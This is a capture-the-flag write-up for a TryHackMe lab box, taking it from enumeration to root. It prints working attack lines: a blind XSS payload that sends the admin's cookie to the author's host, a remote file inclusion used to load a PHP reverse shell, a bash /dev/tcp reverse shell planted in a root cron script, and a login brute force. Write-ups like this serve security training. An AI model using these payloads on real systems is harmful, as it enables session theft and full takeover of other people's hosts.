### Domino

# Platform : TryHackMe

# Difficulty : Medium

# Write up

We start with a nmap enumeration.

```bash
└─$ nmap -sV 10.129.170.78 
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-23 23:41 -0800
Nmap scan report for 10.129.170.78
Host is up (0.049s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.19 seconds
```

We continue with web directory enumeration using gobuster.

```bash
└─$ gobuster dir -u http://10.129.170.78:80 -w /usr/share/wordlists/dirb/common.txt -x txt,php,xml
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.129.170.78:80
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              php,xml,txt
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.hta.xml             (Status: 403) [Size: 278]
.hta                 (Status: 403) [Size: 278]
.hta.txt             (Status: 403) [Size: 278]
.htaccess.xml        (Status: 403) [Size: 278]
.hta.php             (Status: 403) [Size: 278]
.htaccess.txt        (Status: 403) [Size: 278]
.htaccess            (Status: 403) [Size: 278]
.htaccess.php        (Status: 403) [Size: 278]
.htpasswd            (Status: 403) [Size: 278]
.htpasswd.txt        (Status: 403) [Size: 278]
.htpasswd.php        (Status: 403) [Size: 278]
.htpasswd.xml        (Status: 403) [Size: 278]
403.php              (Status: 200) [Size: 322]
admin                (Status: 301) [Size: 314] [--> http://10.129.170.78/admin/]
api                  (Status: 301) [Size: 312] [--> http://10.129.170.78/api/]
auth.php             (Status: 200) [Size: 0]
backup               (Status: 301) [Size: 315] [--> http://10.129.170.78/backup/]
config.php           (Status: 200) [Size: 0]
dashboard.php        (Status: 302) [Size: 0] [--> /index.php]
forgot.php           (Status: 200) [Size: 684]
index.php            (Status: 200) [Size: 861]
index.php            (Status: 200) [Size: 861]
javascript           (Status: 301) [Size: 319] [--> http://10.129.170.78/javascript/]
logout.php           (Status: 302) [Size: 0] [--> /index.php]
server-status        (Status: 403) [Size: 278]
static               (Status: 301) [Size: 315] [--> http://10.129.170.78/static/]
support              (Status: 301) [Size: 316] [--> http://10.129.170.78/support/]
team.php             (Status: 200) [Size: 3747]
Progress: 18452 / 18452 (100.00%)
===============================================================
Finished
===============================================================
```

There's a lot directories. We start by the backup directory. Within it, there's 2 files, README.txt and config.enc that we download. Here's the content of README.txt :

```text
NexusCorp Backup Configuration
================================
config.enc  - Encrypted application configuration (AES-128-ECB)
Decryption key reference: see static/app.js (deployment notes)
```

We discover that the config.enc file is encrypted using AES-128-ECB algorithm and that the decryption key is at the static/app.js. We open this file to retrieve the decryption key.

```text
// NexusCorp Portal - Frontend Utilities
// v2.3.1 - Build 20241115

(function() {
    'use strict';

    // Configuration (TODO: move to env before prod deployment - laura 2024-10-22)
    const CONFIG = {
        apiBase: '/api',
        // Encryption key for backup config decryption - AES-ECB-128
        // Key: N3xusK3y2024!!  (pad to 16 bytes with �)
        _backupKey: 'N3xusK3y2024!!',
        appVersion: '2.3.1'
    };
    [...]
```

Using the given python algorithm, we are able to retrieve in plaintext the file

```python
from cryptography.hazmat.primitives import padding
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

passwd = b"N3xusK3y2024!!"

with open("./Downloads/config.enc", "rb") as f:
    data = f.read()

key = passwd.ljust(16, b"\x00")

decryptor = Cipher(algorithms.AES(key), modes.ECB()).decryptor()
padded_plaintext = decryptor.update(data) + decryptor.finalize()

unpadder = padding.PKCS7(128).unpadder()
plaintext = unpadder.update(padded_plaintext) + unpadder.finalize()

print(plaintext.decode("utf-8"))
```

```bash
└─$ python3 bruteforce_mode_bis.py
{"app_name":"NexusCorp Portal","version":"2.3.1","deploy_env":"production","system_user":"devops"}
```

The thing that is interesting is system_user : devops, we already knew the other information. Looking at the team.php web page, we can see that there's a DevOps engineer : Robert Wilson. We might want to connect to his account. Using burp, we make a sniper attack on the password field, using rockyou.txt as a wordlist. Note : We could also used hydra for this task.

```text
POST /index.php HTTP/1.1
Host: 10.129.170.78
Content-Length: 36
Cache-Control: max-age=0
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0.0.0 Safari/537.36
Origin: http://10.129.170.78
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://10.129.170.78/index.php
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

username=robert.wilson&password=$test$
```
 From this brute force attack, we retrieve its password and connect to its account. We end up on the internal dashboard of the company. Cliking on the "My Profile API" link, we end up on a page with some JSON information. If we look at the URL, we can see there's a high risk of IDOR
 
```text
http://10.129.170.78/api/users/profile.php?id=4
```

By trying some numbers, we can retrieve the first flag of this CTF, on the admin's notes.

```text
http://10.129.170.78/api/users/profile.php?id=1
```

```text
{"id":1,"username":"laura.hayes","email":"laura.hayes@nexus.corp","role":"admin","notes":"[REDACTED]"}
```

Getting back to the dashboard, the link "Open Ticket" lands on a page where the user can submit tickets. We try with subject : test and Message : test. Using Burp, we look at the request and see there's no HttpOnly, which make us think a xss attack could succeed. Classic XSS attacks led to nothing. Maybe a blind XSS attack would work. I opened a php server on my device and tried to connect to this server to know if javascript was processed or not. The payload placed into the ticket field was :

```javascript "><script src=http://192.168.135.4:8081/name></script> 
```

On the server, the connection was made, meaning the javascript code was processed.

```bash
└─$ sudo php -S 0.0.0.0:8081
[Tue Nov 24 01:53:34 2026] PHP 8.4.24 Development Server (http://0.0.0.0:8081) started
[Tue Nov 24 01:54:24 2026] 10.129.170.78:52164 Accepted
[Tue Nov 24 01:54:24 2026] 10.129.170.78:52164 [404]: GET /name - No such file or directory
[Tue Nov 24 01:54:24 2026] 10.129.170.78:52164 Closing
```

As it is processed by the administrator, it's interesting to capture its session cookie, and then use it to connect to the admin panel. The javascript payload used was :

```javascript
"><script>
fetch('http://192.168.135.4:5555/c?x='+document.cookie)
</script>
```

A netcat listener was set up

```bash
└─$ nc -lvnp 5555          
Listening on 0.0.0.0 5555
Connection received on 10.129.170.78 36330
GET /c?x= HTTP/1.1
Host: 192.168.135.4:5555
User-Agent: python-requests/2.31.0
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Cookie: nexus_session=eyJ1c2VyX2lkIjogMSwgInVzZXJuYW1lIjogImxhdXJhLmhheWVzIiwgInJvbGUiOiAiYWRtaW4ifQ==.2d1632df0b5a19cc9a8db3b2e72e612b0110c4e4aaed1265006b8c0bc73f6834
```

Using Burp, we intercepted the admin panel request and added the stolen Cookie line to the request, that led us to an access to the admin panel. Here we could retrieve the second flag :

```bash
Administration Console
Logged in as: laura.hayes

System Status
Internal reference: [REDACTED]
```

The 2nd flag, is the last one I retrieved in my own attempt. So for the following part I'm connected as Robert wilson, a lambda user and not as Laura Hayes, the admin. That don't change much because there's a flawed signature verification in the JWT authentication, that make us able to intercept the web request, change the value of the JWT payload for the admin information and then submit the request to get what we wanted. So we are on the dashboard connected as Robert Wilson. There's a way to look at files via the API. First we need to get a JWT to connect then to the API. 

```text
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJyb2JlcnQud2lsc29uIiwicm9sZSI6InVzZXIiLCJpYXQiOjE3OTU1MTE2MzAsImV4cCI6MTc5NTUxNTIzMH0.Z0v7LMM6KykSsM\/X\/vB4nXW2pg8UhCb9\/FvpjFo3GX8","expires_in":3600,"note":"Use this token as: Authorization: Bearer <token> for \/api\/files.php"}
```

Modifying the token with the admin information, and using it the way the previous note tells us to do, we can retrieve the content of files.php. Here's the URL : http://10.129.170.78/api/files.php?name=/var/www/html/api/files.php and then its content (made it more readable) :

```php

<?php

require_once __DIR__ . "/../auth.php";

header("Content-Type: application/json");

$jwt_payload = null;

if (isset($_SERVER["HTTP_AUTHORIZATION"])) {
    $auth = $_SERVER["HTTP_AUTHORIZATION"];
    if (strpos($auth, "Bearer ") === 0) {
        $jwt_payload = verify_jwt(substr($auth, 7));
    }
}

if (!$jwt_payload) {
    http_response_code(401);
    echo json_encode([
        "error" => "JWT token required. Get one from /api/auth/token.php"
    ]);
    exit;
}

if (($jwt_payload["role"] ?? "") !== "admin") {
    http_response_code(403);
    echo json_encode([
        "error" => "Admin JWT required. Check your token payload."
    ]);
    exit;
}

$name = $_GET["name"] ?? "";

if (!$name) {
    http_response_code(400);
    echo json_encode([
        "error" => "Missing name parameter",
        "usage" => "/api/files.php?name=/var/www/html/filename.txt"
    ]);
    exit;
}

// RFI: fetch remote URL and eval as PHP (allow_url_fopen enabled)
if (
    strpos($name, "http://") === 0 ||
    strpos($name, "https://") === 0
) {
    $remote = @file_get_contents($name);
    if ($remote === false) {
        http_response_code(502);

        echo json_encode([
            "error" => "Could not fetch remote file"
        ]);

        exit;
    }
    ob_start();
    eval(str_replace("<?php", "", $remote));
    $output = ob_get_clean();
    echo json_encode([
        "output" => $output
    ]);
    exit;
}

// Security check: resolve real path to prevent ../ traversal
$real = realpath($name);

if (
    $real === false ||
    strpos($real, '/var/www/html/') !== 0
) {
    http_response_code(403);
    echo json_encode([
        "error" => "Access denied: path must be within /var/www/html/"
    ]);
    exit;
}

if (!file_exists($real)) {
    http_response_code(404);
    echo json_encode([
        "error" => "File not found: " . $real
    ]);
    exit;
}
$content = file_get_contents($real);
echo json_encode([
    "file" => $real,
    "content" => $content
]);
?>
```

If we look at the workflow, there's something really interesting, the program fetches any URL and process it before verifying that URL. This is a RFI vulnerability. Using a php reverse shell, a python web server with the binary, I got a shell access. The URL was http://10.129.170.78/api/files.php?name=http://192.168.135.4:8000/shell.php and I had created a netcat listener on that port before. Note : It requires to give an admin JWT, the same way we already manipulated, either by modifying the Robert's JWT or using directly the admin one. 

```bash
Listening on 0.0.0.0 1234
Connection received on 10.129.170.78 46178
Linux tryhackme-2404 6.17.0-1015-aws #15~24.04.1-Ubuntu SMP Thu May  7 17:00:14 UTC 2026 x86_64 x86_64 x86_64 GNU/Linux
 08:23:18 up 43 min,  0 user,  load average: 0.00, 0.03, 0.00
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU  WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
```

I could retrieve the 3rd flag 

```bash
$ cat /opt/flag3.txt
[REDACTED]
```

I then tried many usual privilege escalation techniques (looking at SUID, sudo -l, cronjobs, etc...), but it wasn't sucessful. I looked at the config.php file :

```bash
}www-data@tryhackme-2404:/var/www/html$ cat config.php
cat config.php
<?php
define('DB_HOST', 'localhost');
define('DB_NAME', 'nexusdb');
define('DB_USER', 'app_user');
define('DB_PASS', 'D3v0ps!2024');
define('JWT_SECRET', 'nexus_jwt_s3cr3t_2024');
define('APP_SECRET', 'nexus_app_k3y_2024');

function get_db() {
    $pdo = new PDO('mysql:host='.DB_HOST.';dbname='.DB_NAME, DB_USER, DB_PASS);
    $pdo->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
    return $pdo;
}
?>
```

We already used the D3v0ps!2024 password, so we might think that this user reuses its passwords. This is what allowed to connect to the devops account (looking at the /etc/passwd, we discover the devops user. also it's given by the CTF). 

```bash
www-data@tryhackme-2404:/var/www/html$su devops
su devops
Password: D3v0ps!2024

devops@tryhackme-2404:/var/www/html$ cd /home/devops
cd /home/devops
devops@tryhackme-2404:~$ cat user.txt
cat user.txt
[REDACTED]
```

Now that we obtained a new user, we make the usual privilege escalation attempts. Using a python HTTP server, I downloaded pspy64 on the target machine, to inspect processes. 

```bash
devops@tryhackme-2404:~$ curl -O http://192.168.135.4:10000/pspy64
curl -O http://192.168.135.4:10000/pspy64
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100 3032k  100 3032k    0     0  1447k      0  0:00:02  0:00:02 --:--:-- 1447k
devops@tryhackme-2404:~$ chmod +x pspy64
chmod +x pspy64
devops@tryhackme-2404:~$ timeout 3m ./pspy64
timeout 3m ./pspy64
pspy - version: v1.2.1 - Commit SHA: f9e6a1590a4312b9faa093d8dc84e19567977a6d


     ██▓███    ██████  ██▓███ ▓██   ██▓
    ▓██░  ██▒▒██    ▒ ▓██░  ██▒▒██  ██▒
    ▓██░ ██▓▒░ ▓██▄   ▓██░ ██▓▒ ▒██ ██░
    ▒██▄█▓▒ ▒  ▒   ██▒▒██▄█▓▒ ▒ ░ ▐██▓░
    ▒██▒ ░  ░▒██████▒▒▒██▒ ░  ░ ░ ██▒▓░
    ▒▓▒░ ░  ░▒ ▒▓▒ ▒ ░▒▓▒░ ░  ░  ██▒▒▒ 
    ░▒ ░     ░ ░▒  ░ ░░▒ ░     ▓██ ░▒░ 
    ░░       ░  ░  ░  ░░       ▒ ▒ ░░  
                   ░           ░ ░     
                               ░ ░     

Config: Printing events (colored=true): processes=true | file-system-events=false ||| Scanning for processes every 100ms and on inotify events ||| Watching directories: [/usr /tmp /etc /home /var /opt] (recursive) | [] (non-recursive)
Draining file system events due to startup...
done
2026/11/24 09:32:57 CMD: UID=1001  PID=2936   | ./pspy64 
2026/11/24 09:32:57 CMD: UID=1001  PID=2935   | timeout 3m ./pspy64 
2026/11/24 09:32:57 CMD: UID=1001  PID=2875   | bash 
2026/11/24 09:32:57 CMD: UID=1001  PID=2864   | (sd-pam) 
2026/11/24 09:32:57 CMD: UID=0     PID=2863   | 
[...]
2026/11/24 09:33:01 CMD: UID=0     PID=2946   | 
2026/11/24 09:33:01 CMD: UID=0     PID=2947   | date +%Y-%m-%d %H:%M:%S 
2026/11/24 09:33:01 CMD: UID=0     PID=2949   | /bin/bash /opt/monitoring/health_report.sh 
2026/11/24 09:33:01 CMD: UID=0     PID=2950   | /bin/bash /opt/monitoring/health_report.sh 
[...]
2026/11/24 09:34:01 CMD: UID=0     PID=2960   | /bin/bash /opt/monitoring/health_report.sh 
2026/11/24 09:34:01 CMD: UID=0     PID=2959   | /bin/bash /opt/monitoring/health_report.sh 
2026/11/24 09:34:01 CMD: UID=0     PID=2961   | /bin/bash /opt/monitoring/health_report.sh 
2026/11/24 09:34:01 CMD: UID=0     PID=2962   | /bin/bash /opt/monitoring/health_report.sh 
2026/11/24 09:34:01 CMD: UID=0     PID=2963   | /bin/bash /opt/monitoring/health_report.sh 
2026/11/24 09:34:01 CMD: UID=0     PID=2965   | /bin/bash /opt/monitoring/health_report.sh 
2026/11/24 09:34:01 CMD: UID=0     PID=2964   | /bin/bash /opt/monitoring/health_report.sh 
[...]
Exiting program... (terminated)
```

The /opt/monitoring/health_report.sh is often called by the system, which leads us to inspect its permissions

```bash
devops@tryhackme-2404:~$ ls -la /opt/monitoring/health_report.sh
ls -la /opt/monitoring/health_report.sh
-rwxrwxr-- 1 root devops 537 May 18  2026 /opt/monitoring/health_report.sh
```

The file is processed by root and is writable by devops. We add to this file a reverse shell and wait for it to connect to our listener. Note : Before altering the file, a good reflex is to look at its behaviour, even if it won't be shown here.

```bash
devops@tryhackme-2404:~$ cat /opt/monitoring/health_report.sh
cat /opt/monitoring/health_report.sh
#!/bin/bash
[...]
setsid bash -i >& /dev/tcp/192.168.135.4/4444 0>&1
```

We retrieve the last flag

```bash
└─$ nc -lvnp 4444          
Listening on 0.0.0.0 4444
Connection received on 10.129.170.78 38244
bash: cannot set terminal process group (-1): Inappropriate ioctl for device
bash: no job control in this shell
root@tryhackme-2404:~# id
id
uid=0(root) gid=0(root) groups=0(root)
root@tryhackme-2404:~# cat root.txt
cat root.txt
THM{pr1v3sc_cr0n_r00t_fl4g5}
```

# Key takeaway

- This not because that we are in a CTF challenge that password or other things cannot be reused.
- Sometimes a Blind attack can work, this not to be excluded only because there's no visible output.
